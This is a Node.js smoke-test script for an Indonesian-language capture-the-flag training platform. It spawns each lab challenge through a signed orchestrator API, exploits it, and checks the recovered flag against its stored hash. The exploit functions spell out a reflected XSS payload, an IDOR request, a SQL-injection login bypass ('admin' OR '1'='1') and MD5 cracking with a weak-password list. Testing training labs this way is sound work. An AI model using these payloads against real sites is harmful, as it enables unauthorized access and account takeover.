#!/usr/bin/env node
// End-to-end smoke test for the booths: spawn each challenge through the signed orchestrator API,
// exploit it through the Lab Proxy, check that the recovered flag matches the hash the platform
// would store, then kill the booth. Flags and secrets are never printed.
//
// Usage: node scripts/smoke-bilik.mjs [challenge-id ...]   (orchestrator must be running)
/* global console, process, fetch, URL, URLSearchParams, setTimeout */
import { createHash, createHmac, randomUUID } from "node:crypto";
import { readFileSync } from "node:fs";
import path from "node:path";
import { fileURLToPath } from "node:url";

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "..");

function readEnv(file) {
  const env = {};
  for (const line of readFileSync(file, "utf8").split("\n")) {
    const m = line.match(/^([A-Z0-9_]+)=(.*)$/);
    if (m) env[m[1]] = m[2].replace(/^"(.*)"$/, "$1");
  }
  return env;
}

const env = readEnv(path.join(ROOT, "services/orchestrator/.env"));
const API = `http://127.0.0.1:${env.ORCHESTRATOR_PORT || 4100}`;
const SECRET = env.ORCHESTRATOR_API_SECRET;
if (!SECRET) {
  console.error("ORCHESTRATOR_API_SECRET kosong di services/orchestrator/.env.");
  process.exit(1);
}

async function signed(method, apiPath, body) {
  const raw = body === undefined ? "" : JSON.stringify(body);
  const ts = String(Math.floor(Date.now() / 1000));
  const cid = randomUUID();
  const bodyHash = createHash("sha256").update(raw).digest("hex");
  const sig = createHmac("sha256", SECRET)
    .update(`${method}:${apiPath}:${ts}:${cid}:${bodyHash}`)
    .digest("hex");
  const res = await fetch(API + apiPath, {
    method,
    headers: {
      "x-correlation-id": cid,
      "x-kancil-timestamp": ts,
      "x-kancil-signature": sig,
      "content-type": "application/json",
    },
    body: raw || undefined,
  });
  const json = await res.json().catch(() => ({}));
  if (!res.ok) throw new Error(`${method} ${apiPath}: ${res.status} ${json.error ?? ""}`);
  return json;
}

const FLAG_RE = /KANCIL\{[^}\s]+\}/;
const WEAK_PASSWORDS = [
  "sunshine",
  "princess",
  "football",
  "iloveyou",
  "superman",
  "starwars",
  "whatever",
  "trustno1",
  "baseball",
  "michael",
];
const md5 = (s) => createHash("md5").update(s).digest("hex");

/** Each exploit receives a fetch helper bound to the booth and returns the flag it found. */
const EXPLOITS = {
  "00-pengenalan-http": async (get) => {
    const res = await get("/");
    return res.headers.get("x-kancil-diagnostik") ?? "";
  },
  "01-berkas-cadangan-terlupa": async (get) => (await get("/config.php.bak")).text(),
  "02-pencarian-pantul-xss": async (get) => {
    const page = await (
      await get("/cari.php?q=" + encodeURIComponent("<script>uji()</script>"))
    ).text();
    if (!page.includes("<script>uji()</script>"))
      throw new Error("payload tidak dipantulkan mentah");
    if (!page.includes('<script src="/bilik.js"></script>'))
      throw new Error("bilik.js tidak dimuat");
    if (FLAG_RE.test(page)) throw new Error("flag bocor di sumber halaman");
    // What window.ambilFlagBilik() does once the injected script runs.
    return (await get("/verifikasi-bilik", { headers: { "X-Kancil-Bilik": "ambil-flag" } })).text();
  },
  "03-dokumen-idor": async (get) => {
    const own = await (await get("/dokumen.php?doc_id=104")).text();
    if (FLAG_RE.test(own)) throw new Error("dokumen milik sendiri sudah berisi flag");
    return (await get("/dokumen.php?doc_id=100")).text();
  },
  "04-masuk-tanpa-sandi-sqli": async (get) => {
    const form = (username, password) =>
      get("/login.php", {
        method: "POST",
        headers: { "content-type": "application/x-www-form-urlencoded" },
        body: new URLSearchParams({ username, password }).toString(),
      });
    const honest = await form("admin", "tebakan-salah");
    if (honest.status !== 401)
      throw new Error(`login jujur seharusnya 401, dapat ${honest.status}`);
    return (await form("admin' OR '1'='1", "apa-saja")).text();
  },
  "07-kata-sandi-tersimpan-lemah": async (get) => {
    const home = await (await get("/")).text();
    if (!home.includes("/debug/akun"))
      throw new Error("petunjuk /debug/akun tidak ada di sumber halaman");
    const debug = await (await get("/debug/akun")).text();
    const hash = debug.match(/koordinator<\/td><td><code>([a-f0-9]{32})</)?.[1];
    if (!hash) throw new Error("hash koordinator tidak terlihat");
    const password = WEAK_PASSWORDS.find((p) => md5(p) === hash);
    if (!password) throw new Error("hash koordinator tidak ada di wordlist");
    const res = await get("/auth.php", {
      method: "POST",
      headers: { "content-type": "application/x-www-form-urlencoded" },
      body: new URLSearchParams({ action: "login", username: "koordinator", password }).toString(),
    });
    return res.text();
  },
};

async function smoke(challengeId) {
  const exploit = EXPLOITS[challengeId];
  if (!exploit) throw new Error("tidak ada skenario eksploitasi");
  const spawned = await signed("POST", "/api/v1/instances/spawn", {
    challenge_id: challengeId,
    user_id: `smoke-${randomUUID().slice(0, 8)}`,
  });
  const { id, flagHash } = spawned.instance;
  const lab = new URL(spawned.labUrl);
  const ticket = lab.searchParams.get("ticket");
  const base = lab.origin + lab.pathname;
  const get = async (p, init = {}) => {
    const url = new URL(base + p);
    url.searchParams.set("ticket", ticket);
    for (let attempt = 0; ; attempt++) {
      const res = await fetch(url, { redirect: "manual", ...init });
      // The booth may need a moment to start listening.
      if (res.status !== 502 || attempt >= 10) return res;
      await new Promise((r) => setTimeout(r, 300));
    }
  };
  try {
    const found = String(await exploit(get)).match(FLAG_RE)?.[0];
    if (!found) throw new Error("flag tidak ditemukan lewat eksploitasi");
    const hash = createHash("sha256").update(found).digest("hex");
    if (hash !== flagHash) throw new Error("flag ditemukan tetapi tidak cocok dengan hash bilik");
  } finally {
    await signed("POST", `/api/v1/instances/${id}/kill`, { reason: "user_requested" }).catch(
      () => {},
    );
  }
}

const ids = process.argv.slice(2).length > 0 ? process.argv.slice(2) : Object.keys(EXPLOITS);
let failed = 0;
for (const id of ids) {
  try {
    await smoke(id);
    console.log(`LULUS  ${id}`);
  } catch (err) {
    failed++;
    console.log(`GAGAL  ${id}: ${err instanceof Error ? err.message : String(err)}`);
  }
}
process.exit(failed === 0 ? 0 : 1);
